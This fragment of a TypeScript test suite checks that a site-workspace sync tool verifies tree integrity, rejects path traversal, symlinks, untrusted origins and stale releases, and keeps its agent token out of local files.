						return new Response('{}', { status: 200 });
					}
				})
			).rejects.toThrow(/untrusted origin/i);
			expect(fetched).toBe(false);
		} finally {
			if (prevAgentToken === undefined) delete process.env.CUBICUBE_AGENT_TOKEN;
			else process.env.CUBICUBE_AGENT_TOKEN = prevAgentToken;
		}
	});
});

describe('Agent source integrity and isolated preview handoff', () => {
	const baseCommitSha = 'c'.repeat(40);
	const remoteImage = {
		path: 'static/cover.jpg',
		sha256: 'b'.repeat(64),
		bytes: 2048,
		contentType: 'image/jpeg'
	};
	const treeFor = (mode: string) =>
		fixtureTree(mode, 'src/routes/+page.svelte', '<main>Original</main>', [
			[remoteImage.path, remoteImage.sha256]
		]);
	const pull = {
		ok: true,
		treeSha: treeFor('managed_core_cubi'),
		domainId: 'dom-321',
		domainName: 'example.link',
		mode: 'managed_core_cubi',
		baseCommitSha,
		source: 'active_release',
		releaseId: 'release-1',
		previewId: 'prv-old',
		editableFiles: [{ path: 'src/routes/+page.svelte', content: '<main>Original</main>' }],
		contextFiles: [{ path: '_context/CUBI_AGENT_GUIDE.md', content: '# Read me' }],
		r2Assets: [remoteImage]
	};
	const state = {
		ok: true,
		domainId: pull.domainId,
		mode: pull.mode,
		lineage: { ready: true, baseCommitSha },
		activeRelease: { id: pull.releaseId }
	};
	const preview = {
		ok: true,
		domainId: pull.domainId,
		mode: pull.mode,
		baseCommitSha,
		queued: true,
		previewId: 'prv-new',
		deploymentId: 'job-1',
		treeSha: 'd'.repeat(64)
	};
	function opts(workspaceDir: string, overrides: Record<string, unknown> = {}) {
		return {
			domainId: pull.domainId,
			workspaceDir,
			agentToken: 'unit-token',
			fetchFn: async () =>
				Response.json({ ...pull, treeSha: treeFor(String(overrides.mode ?? pull.mode)), ...overrides })
		};
	}

	it('fails closed if the response loses an asset or does not prove its tree', async () => {
		for (const change of [{ treeSha: undefined }, { r2Assets: [] }, { treeSha: 'a'.repeat(64) }]) {
			const dir = makeTempDir('ocs-partial-');
			await expect(cubiCodePull(opts(dir, change))).rejects.toThrow(/tree integrity/);
			expect(readdirSync(dir)).toEqual([]);
		}
	});

	it('defaults to the active release and preserves remote assets when pushing an edited managed page', async () => {
		const workspaceDir = makeTempDir('ocs-managed-');
		const options = opts(workspaceDir);
		const original = await cubiCodePull({
			...options,
			fetchFn: async (_url, init) => {
				expect(JSON.parse(String(init?.body))).toEqual({ preferSource: 'active_release' });
				return Response.json(pull);
			}
		});
		expect(original).toMatchObject({ releaseId: 'release-1', previewId: 'prv-old', r2AssetCount: 1 });
		expect(readFileSync(join(workspaceDir, '.cubi-sync.json'), 'utf8')).not.toContain('unit-token');
		writeFileSync(join(workspaceDir, pull.editableFiles[0].path), '<main>Update</main>');
		expect(cubiCodeValidate({ workspaceDir })).toMatchObject({ binaryAssetCount: 1, totalAssetBytes: 2048 });
		const pushed = await cubiCodePushPreview({
			...options,
			fetchFn: async (url, init) => {
				if (String(url).endsWith('/status')) return Response.json(state);
				expect(String(url)).toMatch(/\/preview$/);
				const body = JSON.parse(String(init?.body));
				expect(body).toMatchObject({ expectedBaseCommitSha: baseCommitSha, expectedReleaseId: 'release-1' });
				expect(body.files).toEqual([
					expect.objectContaining({ path: pull.editableFiles[0].path, content: '<main>Update</main>' }),
					{ ...remoteImage, kind: 'r2_asset' }
				]);
				return Response.json(preview);
			}
		});
		expect(pushed).toMatchObject({
			ok: true,
			skippedAssets: 1,
			uploadedAssets: 0,
			baseCommitSha,
			previewId: 'prv-new'
		});
		mkdirSync(join(workspaceDir, 'static'));
		writeFileSync(join(workspaceDir, remoteImage.path), Buffer.from([1, 2, 3]));
		expect(cubiCodeValidate({ workspaceDir })).toMatchObject({ binaryAssetCount: 1, totalAssetBytes: 3 });
	});

	it('installs pinned branch source without a prior release and carries an explicit null release precondition', async () => {
		const workspaceDir = makeTempDir('ocs-first-');
		const options = opts(workspaceDir, { source: 'github_branch', releaseId: null, previewId: null });
		const result = await cubiCodePull(options);
		expect(result).toMatchObject({ releaseId: null, baseCommitSha });
		await cubiCodePushPreview({
			...options,
			fetchFn: async (url, init) => {
				if (String(url).endsWith('/status')) return Response.json({ ...state, activeRelease: null });
				expect(JSON.parse(String(init?.body))).toMatchObject({ expectedReleaseId: null });
				return Response.json(preview);
			}
		});
	});

	it('requires explicit legacy recovery and pins the promoted preview before upload and at dispatch', async () => {
		const workspaceDir = makeTempDir('ocs-promoted-');
		const record = {
			source: 'promoted_preview',
			mode: 'universal_app',
			releaseId: null,
			baseCommitSha: null,
			previewId: 'prv-live'
		};
		const options = opts(workspaceDir, record);
		await expect(cubiCodePull(options)).rejects.toThrow(/source is unavailable/);
		await expect(cubiCodePull({ ...options, preferSource: 'auto' })).rejects.toThrow(/source is unavailable/);
		for (const invalid of [
			{ releaseId: undefined },
			{ releaseId: 'rel-existing' },
			{ previewId: null },
			{ mode: 'managed_core_cubi' }
		]) {
			await expect(
				cubiCodePull({ ...opts(workspaceDir, { ...record, ...invalid }), preferSource: 'promoted_preview' })
			).rejects.toThrow(/source is unavailable/);
		}
		await expect(cubiCodePull({ ...options, preferSource: 'promoted_preview' })).resolves.toMatchObject(
			record
		);
		const status = {
			ok: true,
			domainId: pull.domainId,
			mode: record.mode,
			activeRelease: null,
			latestPromotedPreviewId: record.previewId
		};
		for (const drift of [
			{ latestPromotedPreviewId: 'prv-newer' },
			{ latestPromotedPreviewId: undefined },
			{ activeRelease: { id: 'release-1' } }
		]) {
			const fetchFn = vi.fn(async () => Response.json({ ...status, ...drift }));
			await expect(cubiCodePushPreview({ ...options, fetchFn })).rejects.toThrow(/changed/);
			expect(fetchFn).toHaveBeenCalledOnce();
		}
		const pushed = await cubiCodePushPreview({
			...options,
			fetchFn: async (url, init) => {
				if (String(url).endsWith('/status')) return Response.json(status);
				expect(JSON.parse(String(init?.body))).toMatchObject({
					expectedReleaseId: null,
					expectedPromotedPreviewId: record.previewId
				});
				return Response.json({ ...preview, mode: record.mode, baseCommitSha: null });
			}
		});
		expect(pushed).toMatchObject({ ok: true, previewId: preview.previewId });
	});

	it('keeps a managed installation intact when inspecting a different branch or preview base', async () => {
		const workspaceDir = makeTempDir('ocs-independent-');
		await cubiCodePull(opts(workspaceDir));
		for (const preferSource of ['latest_manifest', 'github_branch'] as const) {
			const alternate = {
				source: preferSource,
				baseCommitSha: 'e'.repeat(40),
				releaseId: null,
				previewId: null
			};
			await expect(cubiCodePull({ ...opts(workspaceDir, alternate), preferSource })).rejects.toThrow(
				/different managed base/
			);
			const inspect = opts(makeTempDir('ocs-inspect-'), alternate);
			await expect(cubiCodePull({ ...inspect, preferSource })).resolves.toMatchObject({
				source: preferSource
			});
			await expect(
				cubiCodePushPreview({
					...inspect,
					fetchFn: async () =>
						Response.json({
							...state,
							lineage: { ready: true, baseCommitSha: alternate.baseCommitSha },
							activeRelease: { id: pull.releaseId, gitCommitSha: baseCommitSha }
						})
				})
			).rejects.toThrow(/changed/);
		}
		expect(existsSync(join(workspaceDir, '.snapshots'))).toBe(false);
	});

	it('requires an explicit fallback to start from a scaffold and rejects a response without a pinned base', async () => {
		const options = opts(makeTempDir('ocs-scaffold-'), {
			mode: 'universal_app',
			source: 'starter_scaffold',
			baseCommitSha: null,
			releaseId: null,
			previewId: null
		});
		await expect(cubiCodePull(options)).rejects.toThrow(/source is unavailable/);
		await expect(cubiCodePull({ ...options, preferSource: 'auto' })).resolves.toMatchObject({
			source: 'starter_scaffold'
		});
		const active = opts(makeTempDir('ocs-legacy-'), { mode: 'universal_app', baseCommitSha: null });
		await cubiCodePull(active);
		await expect(
			cubiCodePushPreview({
				...active,
				fetchFn: async (url) =>
					Response.json(
						String(url).endsWith('/status')
							? { ...state, mode: 'universal_app', lineage: null }
							: { ...preview, mode: 'universal_app', baseCommitSha: undefined }
					)
			})
		).rejects.toThrow(/cubi_code_status/);
	});

	it('rejects unrequested fallback, inconsistent identity, malformed paths or corrupt text without changing a local tree', async () => {
		const workspaceDir = makeTempDir('ocs-guard-');
		await cubiCodePull(opts(workspaceDir));
		const file = join(workspaceDir, pull.editableFiles[0].path);
		writeFileSync(file, 'local edits');
		for (const overrides of [
			{ source: 'starter_scaffold' },
			{ source: 'latest_manifest' },
			{ source: 'github_branch', baseCommitSha: null },
			{ domainId: 'dom-elsewhere' },
			{ contextFiles: [{ path: 'index.html', content: 'wrong' }] },
			{ editableFiles: [...pull.editableFiles, { path: '../move.txt', content: 'wrong' }] },
			{ editableFiles: [...pull.editableFiles, { path: 'src/Routes/+page.svelte', content: 'wrong' }] },
			{ editableFiles: [...pull.editableFiles, { path: '.cubi-sync.json', content: 'wrong' }] },
			{ editableFiles: [{ ...pull.editableFiles[0], sha256: 'e'.repeat(64) }] },
			{ r2Assets: [{ ...remoteImage, sha256: 'bad' }] }
		]) {
			await expect(cubiCodePull(opts(workspaceDir, overrides))).rejects.toThrow();
			expect(readFileSync(file, 'utf8')).toBe('local edits');
			expect(existsSync(join(workspaceDir, '.snapshots'))).toBe(false);
		}
	});

	it('blocks unrelated directories and conflicting targets, and detects stale releases before uploading', async () => {
		const workspaceDir = makeTempDir('ocs-bound-');
		const options = opts(workspaceDir);
		writeFileSync(join(workspaceDir, 'my-files.txt'), 'private');
		await expect(cubiCodePull(options)).rejects.toThrow(/unrelated files/);
		rmSync(join(workspaceDir, 'my-files.txt'));
		await cubiCodePull(options);
		const fetchFn = vi.fn(async () => Response.json(state));
		for (const conflict of [
			{ domainId: 'dom-other' },
			{ mode: 'universal_app' as const },
			{ controlPlaneUrl: 'https://dev.cubicube.com' },
			{ controlPlaneUrl: 'https://example.org' }
		]) {
			await expect(cubiCodePushPreview({ ...options, ...conflict, fetchFn })).rejects.toThrow();
		}
		expect(fetchFn).not.toHaveBeenCalled();
		writeFileSync(join(workspaceDir, 'new.png'), Buffer.from([1]));
		for (const conflict of [
			{ activeRelease: { id: 'release-2' } },
			{ lineage: { ready: true, baseCommitSha: 'e'.repeat(40) } },
			{ lineage: null }
		]) {
			const requests: string[] = [];
			await expect(
				cubiCodePushPreview({
					...options,
					fetchFn: async (url) => {
						requests.push(String(url));
						return Response.json({ ...state, ...conflict });
					}
				})
			).rejects.toThrow(/changed/);
			expect(requests).toEqual(['https://cubicube.com/api/v1/workspace/dom-321/status']);
		}
	});

	it('stops after a failed asset lookup or concurrent edit and never reports a failed dispatch as queued', async () => {
		const workspaceDir = makeTempDir('ocs-asset-');
		const options = opts(workspaceDir);
		await cubiCodePull(options);
		const asset = join(workspaceDir, 'new.png');
		writeFileSync(asset, Buffer.from([1]));
		for (const status of [403, 404]) {
			const methods: string[] = [];
			await expect(
				cubiCodePushPreview({
					...options,
					fetchFn: async (_, init) => {
						methods.push(String(init?.method));
						if (init?.method === 'GET') return Response.json(state);
						if (status === 404) writeFileSync(asset, Buffer.from([2]));
						return new Response(null, { status });
					}
				})
			).rejects.toThrow(/Asset/);
			expect(methods).toEqual(['GET', 'HEAD']);
		}
		rmSync(asset);
		for (const overrides of [
			{ queued: false },
			{ previewId: null },
			{ baseCommitSha: 'e'.repeat(40) },
			{ baseCommitSha: undefined }
		]) {
			await expect(
				cubiCodePushPreview({
					...options,
					fetchFn: async (url) =>
						Response.json(String(url).endsWith('/status') ? state : { ...preview, ...overrides })
				})
			).rejects.toThrow(/cubi_code_status/);
		}
	});

	it('rejects symlinks, malformed metadata, disallowed binary types and nested platform files', async () => {
		const workspaceDir = makeTempDir('ocs-guards-');
		const options = opts(workspaceDir);
		await cubiCodePull(options);
		mkdirSync(join(workspaceDir, 'sub'));
		for (const path of ['sub/package.json', 'module.wasm', 'file.txt', 'pnpm-lock.yaml', 'sub/private.key']) {
			writeFileSync(join(workspaceDir, path), path.endsWith('json') ? '{}' : Buffer.from([0, 1, 2]));
		}
		expect(cubiCodeValidate({ workspaceDir }).errors).toHaveLength(5);
		const outside = makeTempDir('ocs-outside-');
		symlinkSync(outside, join(workspaceDir, '.snapshots'), 'junction');
		await expect(cubiCodePull(options)).rejects.toThrow(/Symlink/);
		expect(readdirSync(outside)).toEqual([]);
		writeFileSync(join(workspaceDir, '.cubi-sync.json'), '{');
		await expect(cubiCodePushPreview(options)).rejects.toThrow(/Invalid .cubi-sync.json/);
	});
});
